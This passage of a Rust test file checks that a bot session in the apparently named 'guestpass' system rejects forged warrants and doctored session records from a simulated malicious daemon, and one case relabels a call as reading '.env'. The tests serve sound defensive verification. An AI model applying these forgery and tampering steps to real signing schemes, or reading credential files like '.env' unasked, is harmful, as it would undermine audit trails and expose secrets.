            .ttl(TTL)
            .extension(MANIFEST_EXTENSION, manifest().hash().unwrap().to_vec())
            .max_depth(0)
            .build(root)
            .unwrap();
        assert!(warrant.is_terminal());
        (warrant, manifest())
    })
    .await;
    assert!(session.is_ok());
}

/// Mints the warrant a forger sends with an added item, `item` in `grown`,
/// and may change the item as sent.
type StepUp =
    fn(&SigningKey, &tenuo::PublicKey, &Manifest, &mut guestpass_manifest::Item) -> tenuo::Warrant;

/// An added item is kept only with the warrant the sharer's daemon mints
/// for it: from the session root, held by the bot's key, for exactly that
/// item, over the manifest with it appended. Anything else ends the
/// session, and nothing more is signed.
#[tokio::test]
async fn an_added_item_needs_its_own_warrant() {
    let cases: [(&str, StepUp, bool); 7] = [
        (
            "as the daemon mints it",
            |root, holder, grown, item| {
                mint_step_up(root, holder.clone(), grown, item.id, TTL).unwrap()
            },
            true,
        ),
        (
            "as 0.1.5 mints it",
            |root, holder, grown, item| as_015(root, holder, grown, item.id),
            true,
        ),
        (
            "held by another key",
            |root, _, grown, item| {
                let other = SigningKey::generate().public_key();
                mint_step_up(root, other, grown, item.id, TTL).unwrap()
            },
            false,
        ),
        (
            "issued by another root",
            |_, holder, grown, item| {
                let other = SigningKey::generate();
                mint_step_up(&other, holder.clone(), grown, item.id, TTL).unwrap()
            },
            false,
        ),
        (
            "over another manifest",
            |root, holder, grown, item| {
                let mut other = grown.clone();
                if let Some(last) = other.items.last_mut() {
                    last.target = Target::Read {
                        path: "src/other.mjs".into(),
                        max_bytes: 1024,
                        file_id: FileId { dev: 1, ino: 98 },
                    };
                }
                mint_step_up(root, holder.clone(), &other, item.id, TTL).unwrap()
            },
            false,
        ),
        (
            "for more than the item",
            |root, holder, grown, item| {
                let ids = BTreeSet::from([1, item.id]);
                mint_claimant(root, holder.clone(), grown, &ids, TTL).unwrap()
            },
            false,
        ),
        (
            "under another item's ID",
            |root, holder, grown, item| {
                item.id = 2;
                mint_claimant(root, holder.clone(), grown, &BTreeSet::from([2]), TTL).unwrap()
            },
            false,
        ),
    ];
    for (case, mint, kept) in cases {
        let (session, mut forger, _bot, _sharer) = forged(honest).await;
        let session = session.unwrap();
        let answered = tokio::spawn(async move {
            let Some(ToDaemon::RequestItem { .. }) = read_msg(&mut forger.recv).await.unwrap()
            else {
                panic!("{case}: expected a request");
            };
            let mut grown = manifest();
            let target = Target::Read {
                path: "src/db.mjs".into(),
                max_bytes: 1024,
                file_id: FileId { dev: 1, ino: 99 },
            };
            let id = grown.append("sources", target).unwrap();
            let mut item = grown.get(id).unwrap().clone();
            let warrant = mint(&forger.root, &forger.holder, &grown, &mut item);
            let added = ToShim::ItemAdded {
                item,
                warrant: encode_warrant(&warrant).unwrap(),
            };
            write_msg(&mut forger.send, &added).await.unwrap();
            forger
        });
        let added = session.request_item(read("src/db.mjs"), "why").await;
        let mut forger = answered.await.unwrap();
        if kept {
            let item = added.unwrap();
            assert_eq!(
                session.chain_for(item.id)[0].authorized_holder(),
                &forger.holder
            );
            continue;
        }
        assert_eq!(added.unwrap_err(), ADDED_MISMATCH, "{case}");
        assert!(session.added_items().is_empty(), "{case}");
        // Every later request is told why, and nothing more is sent.
        assert_eq!(session.call_item(1).await.unwrap_err(), ADDED_MISMATCH);
        let next = read_msg::<ToDaemon>(&mut forger.recv).await.unwrap();
        assert!(next.is_none(), "{case}: {next:?}");
    }
}

/// A record as a forger makes it: starting with `holder` and `claim`, and,
/// with `call_by`, one answered call signed by that key.
fn record_of(
    forger: &Forger,
    holder: &tenuo::PublicKey,
    claim: Option<ClaimProof>,
    call_by: Option<&SigningKey>,
) -> Record {
    let mut record = Record::new(Start {
        manifest: B64::encode(&manifest().hash().unwrap()),
        policy_source: "vitejs/vite".into(),
        policy_commit: "3f9c2e1".into(),
        repository: "vitejs/vite".into(),
        workflow: "guestpass-triage.yml".into(),
        workflow_sha: Some("abc123".into()),
        run_id: "1492810442".into(),
        actor_id: SHARER_ACTOR.into(),
        holder: B64::encode(&holder.to_bytes()),
        at: now_unix(),
        runner: Some("github-hosted".into()),
        workflow_check: None,
        sandbox: None,
        repository_id: Some("123".into()),
        claim,
    });
    if let Some(key) = call_by {
        let warrant = mint_claimant(
            &forger.root,
            key.public_key(),
            &manifest(),
            &BTreeSet::from([1]),
            TTL,
        )
        .unwrap();
        let args = call_args(manifest().get(1).unwrap());
        let pop = warrant.sign(key, "read_file", &args).unwrap();
        record.call(
            "read_file",
            &args,
            &[encode_warrant(&warrant).unwrap()],
            &B64::encode(&pop.to_bytes()),
            now_unix(),
            CallOutcome::Answered {
                item: 1,
                target: "read vite.config.ts".into(),
                output: B64::encode(&[0u8; 32]),
                exit_code: None,
                stopped: None,
                network: None,
            },
        );
    }
    record
}

/// Answers the bot's review with `record`, approved by the session root.
async fn approve(forger: &mut Forger, record: Record) {
    let Some(ToDaemon::Review { passages }) = read_msg(&mut forger.recv).await.unwrap() else {
        panic!("expected a review");
    };
    let msg = approval_message(
        Decision::Post,
        &check_for_review(&passages).unwrap(),
        &BTreeSet::new(),
        &record.digest().unwrap(),
        &checks_digest(&[]).unwrap(),
    );
    let reviewed = ToShim::Reviewed {
        decision: Decision::Post,
        removed: Vec::new(),
        approval: B64::encode(&forger.root.sign(&msg).to_bytes()),
        record: Box::new(record),
        checks: Vec::new(),
    };
    write_msg(&mut forger.send, &reviewed).await.unwrap();
}

/// The bot builds a bundle only from a record of its own session: one that
/// names its key and exactly its claim, with every call signed by that key.
/// A reporter's machine could otherwise make a key of its own and sign
/// calls the bot never made, and the record would check out on its own.
#[tokio::test]
async fn the_shim_builds_no_bundle_from_another_sessions_record() {
    type Forge = fn(&Forger) -> Record;
    let cases: [(&str, Forge, Option<&str>); 9] = [
        (
            "its own",
            |f| record_of(f, &f.holder, Some(f.claim.clone()), None),
            None,
        ),
        (
            "another key, which signed a call",
            |f| {
                let key = SigningKey::generate();
                record_of(f, &key.public_key(), Some(f.claim.clone()), Some(&key))
            },
            Some("names another key"),
        ),
        (
            "another token",
            |f| {
                let claim = ClaimProof {
                    token: "e30.e30.c2ln".into(),
                    ..f.claim.clone()
                };
                record_of(f, &f.holder, Some(claim), None)
            },
            Some("names another claim"),
        ),
        (
            "no claim",
            |f| record_of(f, &f.holder, None, None),
            Some("names another claim"),
        ),
        (
            "a call by another key",
            |f| {
                let key = SigningKey::generate();
                record_of(f, &f.holder, Some(f.claim.clone()), Some(&key))
            },
            Some("this bot made 0"),
        ),
        (
            "another runner type",
            |f| {
                let mut record = record_of(f, &f.holder, Some(f.claim.clone()), None);
                record.start.runner = Some("self-hosted".into());
                record
            },
            Some("another run"),
        ),
        (
            "another workflow",
            |f| {
                let mut record = record_of(f, &f.holder, Some(f.claim.clone()), None);
                record.start.workflow = "release.yml".into();
                record
            },
            Some("another run"),
        ),
        (
            "another actor",
            |f| {
                let mut record = record_of(f, &f.holder, Some(f.claim.clone()), None);
                record.start.actor_id = "1".into();
                record
            },
            Some("another run"),
        ),
        (
            "another policy commit",
            |f| {
                let mut record = record_of(f, &f.holder, Some(f.claim.clone()), None);
                record.start.policy_commit = "0000000".into();
                record
            },
            Some("another policy or manifest"),
        ),
    ];
    for (case, forge_record, refused) in cases {
        let (session, mut forger, _bot, sharer) = forged(honest).await;
        let session = session.unwrap();
        let record = forge_record(&forger);
        // The forger is kept until the review is read, as a daemon does.
        let answered = tokio::spawn(async move {
            approve(&mut forger, record).await;
            forger
        });
        let reviewed = session.review(DRAFT).await;
        let _forger = answered.await.unwrap();
        match refused {
            None => {
                let bundle = reviewed.unwrap();
                bundle.verify(sharer.id().as_bytes()).unwrap();
            }
            Some(why) => {
                let err = reviewed.err().unwrap();
                assert!(err.contains(why), "{case}: {err}");
            }
        }
    }
}

/// The bot builds a bundle only from a record that lists exactly what it
/// did, each answered as it was. A reporter's machine that keeps the bot's
/// key and claim cannot relabel, repeat, reorder or add entries around the
/// bot's real call and request, or put words of its own in them.
#[tokio::test]
async fn the_shim_builds_no_bundle_from_a_doctored_record() {
    type Doctor = fn(&mut Record);
    let cases: [(&str, Doctor, Option<&str>); 15] = [
        ("as it was", |_| {}, None),
        (
            "another manifest",
            |r| r.start.manifest = B64::encode(&[0u8; 32]),
            Some("another policy or manifest"),
        ),
        (
            "a network",
            |r| {
                if let guestpass_session::record::Entry::Call {
                    outcome: CallOutcome::Answered { network, .. },
                    ..
                } = &mut r.entries[0]
                {
                    *network = Some(guestpass_session::record::RunNetwork::Online);
                }
            },
            Some("entry 1"),
        ),
        (
            "stopped early",
            |r| {
                if let guestpass_session::record::Entry::Call {
                    outcome: CallOutcome::Answered { stopped, .. },
                    ..
                } = &mut r.entries[0]
                {
                    *stopped = Some("timed out".into());
                }
            },
            Some("entry 1"),
        ),
        (
            "another target",
            |r| {
                if let guestpass_session::record::Entry::Call {
                    outcome: CallOutcome::Answered { target, .. },
                    ..
                } = &mut r.entries[0]
                {
                    *target = "read .env".into();
                }
            },
            Some("entry 1"),
        ),
        (
            "another item",
            |r| {
                if let guestpass_session::record::Entry::Call {
                    outcome: CallOutcome::Answered { item, .. },
                    ..
                } = &mut r.entries[0]
                {
                    *item = 2;
                }
            },
            Some("entry 1"),
        ),
        (
            "another output",
            |r| {
                if let guestpass_session::record::Entry::Call {
                    outcome: CallOutcome::Answered { output, .. },
                    ..
                } = &mut r.entries[0]
                {
                    *output = B64::encode(&[0u8; 32]);
                }
            },
            Some("entry 1"),
        ),
        (
            "an exit code",
            |r| {
                if let guestpass_session::record::Entry::Call {
                    outcome: CallOutcome::Answered { exit_code, .. },
                    ..
                } = &mut r.entries[0]
                {
                    *exit_code = Some(0);
                }
            },
            Some("entry 1"),
        ),
        (
            "failed instead",
            |r| {
                if let guestpass_session::record::Entry::Call { outcome, .. } = &mut r.entries[0] {
                    *outcome = CallOutcome::Failed {
                        item: 1,
                        target: "read vite.config.ts".into(),
                    };
                }
            },
            Some("entry 1"),
        ),
        (
            "refused in its own words",
            |r| {
                r.entries[1] = guestpass_session::record::Entry::Call {
                    tool: "read_file".into(),
                    args: Default::default(),
                    chain: Vec::new(),
                    pop: B64::encode(&[]),
                    at: now_unix(),
                    outcome: CallOutcome::Refused {
                        reason: "see https://example.com".into(),
                    },
                };
            },
            Some("entry 2"),
        ),
        (
            "the request with its path",
            |r| {
                if let guestpass_session::record::Entry::Request { request, .. } = &mut r.entries[1]
                {
                    *request = read("src/db.mjs");
                }
            },
            Some("entry 2"),
        ),
        (
            "the request added",
            |r| {
                if let guestpass_session::record::Entry::Request { added, .. } = &mut r.entries[1] {
                    *added = Some(7);
                }
            },
            Some("entry 2"),
        ),
        (
            "the request with a reason",
            |r| {
                if let guestpass_session::record::Entry::Request { reason, .. } = &mut r.entries[1]
                {
                    *reason = "the bot insisted".into();
                }
            },
            Some("entry 2"),
        ),
        ("the other order", |r| r.entries.swap(0, 1), Some("entry 1")),
        (
            "the call twice",
            |r| {
                let call = r.entries[0].clone();
                r.entries.insert(1, call);
            },
            Some("lists 3 calls and requests, and this bot made 2"),
        ),
    ];
    for (case, doctor, refused) in cases {
        let (session, mut forger, _bot, sharer) = forged(honest).await;
        let session = session.unwrap();
        let answering = tokio::spawn(async move {
            let Some(ToDaemon::Call {
                id,
                chain,
                tool,
                args,
                pop,
            }) = read_msg(&mut forger.recv).await.unwrap()
            else {
                panic!("{case}: expected a call");
            };
            let output = ToolOutput::Read {
                text: Some("export default {}".into()),
                size: 17,
                truncated: false,
                redactions: 0,
            };
            let result = ToShim::CallResult {
                id,
                item: Some(1),
                denied: None,
                output: Some(output.clone()),
                error: None,
            };
            write_msg(&mut forger.send, &result).await.unwrap();
            let Some(ToDaemon::RequestItem { request, .. }) =
                read_msg(&mut forger.recv).await.unwrap()
            else {
                panic!("{case}: expected a request");
            };
            let not_added = ToShim::ItemNotAdded {
                reason: guestpass_session::daemon::NOT_ADDED.into(),
            };
            write_msg(&mut forger.send, &not_added).await.unwrap();
            // The record an honest daemon keeps, then doctored.
            let mut record = record_of(&forger, &forger.holder, Some(forger.claim.clone()), None);
            let hash = B64::encode(&record.output_hash(&output));
            record.call(
                &tool,
                &args,
                &chain,
                &pop,
                now_unix(),
                CallOutcome::Answered {
                    item: 1,
                    target: "read vite.config.ts".into(),
                    output: hash,
                    exit_code: None,
                    stopped: None,
                    network: None,
                },
            );
            record
                .entries
                .push(guestpass_session::record::Entry::Request {
                    request: guestpass_session::record::unrecorded(&request),
                    reason: String::new(),
                    added: None,
                    refused: Some("not added".into()),
                    at: now_unix(),
                });
            doctor(&mut record);
            approve(&mut forger, record).await;
            forger
        });
        assert!(session.call_item(1).await.unwrap().output.is_ok(), "{case}");
        assert!(
            session
                .request_item(read("src/db.mjs"), "why")
                .await
                .is_err(),
            "{case}"
        );
        let reviewed = session.review(DRAFT).await;
        let _forger = answering.await.unwrap();
        match refused {
            None => {
                let bundle = reviewed.unwrap();
                bundle.verify(sharer.id().as_bytes()).unwrap();
            }
            Some(why) => {
                let err = reviewed.err().unwrap();
                assert!(err.contains(why), "{case}: {err}");
            }
        }
    }
}

/// A call the sharer refused is recorded by tool and kind only, so the
/// bot posts no words of the sharer's machine's own for it.
#[tokio::test]
async fn a_refused_call_is_recorded_by_kind_only() {
    for (reason, kept) in [
        ("not authorized", true),
        ("not authorized; see https://example.com", false),
    ] {
        let (session, mut forger, _bot, sharer) = forged(honest).await;
        let session = session.unwrap();
        let answering = tokio::spawn(async move {
            let Some(ToDaemon::Call { id, .. }) = read_msg(&mut forger.recv).await.unwrap() else {
                panic!("expected a call");
            };
            let denied = ToShim::CallResult {
                id,
                item: None,
                denied: Some("the call is not authorized: expired".into()),
                output: None,
                error: None,
            };
            write_msg(&mut forger.send, &denied).await.unwrap();
            let mut record = record_of(&forger, &forger.holder, Some(forger.claim.clone()), None);
            record.entries.push(guestpass_session::record::Entry::Call {
                tool: "read_file".into(),
                args: Default::default(),
                chain: Vec::new(),
                pop: B64::encode(&[]),
                at: now_unix(),
                outcome: CallOutcome::Refused {
                    reason: reason.into(),
                },
            });
            approve(&mut forger, record).await;
            forger
        });
        assert!(session.call_item(1).await.is_err());
        let reviewed = session.review(DRAFT).await;
        let _forger = answering.await.unwrap();
        match kept {
            true => {
                reviewed.unwrap().verify(sharer.id().as_bytes()).unwrap();
            }
            false => assert!(reviewed.err().unwrap().contains("entry 1"), "{reason}"),
        }
    }
}

/// A call the bot stopped waiting for is recorded as cancelled, as the
/// sharer told the bot, not as failed.
#[tokio::test]
async fn a_cancelled_call_is_recorded_as_cancelled() {
    for (failed, kept) in [(false, true), (true, false)] {
        let (session, mut forger, _bot, sharer) = forged(honest).await;
        let session = session.unwrap();
        let answering = tokio::spawn(async move {
            let Some(ToDaemon::Call {
                id,
                chain,
                tool,
                args,
                pop,
            }) = read_msg(&mut forger.recv).await.unwrap()
            else {
                panic!("expected a call");
            };
            let cancelled = ToShim::CallResult {
                id,
                item: Some(1),
                denied: None,
                output: None,
                error: Some(guestpass_session::CANCELLED.into()),
            };
            write_msg(&mut forger.send, &cancelled).await.unwrap();
            let mut record = record_of(&forger, &forger.holder, Some(forger.claim.clone()), None);
            let target = "read vite.config.ts".to_string();
            let outcome = match failed {
                true => CallOutcome::Failed { item: 1, target },
                false => CallOutcome::Cancelled { item: 1, target },
            };
            record.call(&tool, &args, &chain, &pop, now_unix(), outcome);
            approve(&mut forger, record).await;
            forger
        });
        let called = session.call_item(1).await.unwrap();
        assert!(called.output.is_err());
        let reviewed = session.review(DRAFT).await;
        let _forger = answering.await.unwrap();
        match kept {
            true => {
                reviewed.unwrap().verify(sharer.id().as_bytes()).unwrap();
            }
            false => assert!(reviewed.err().unwrap().contains("entry 1")),
        }
    }
}
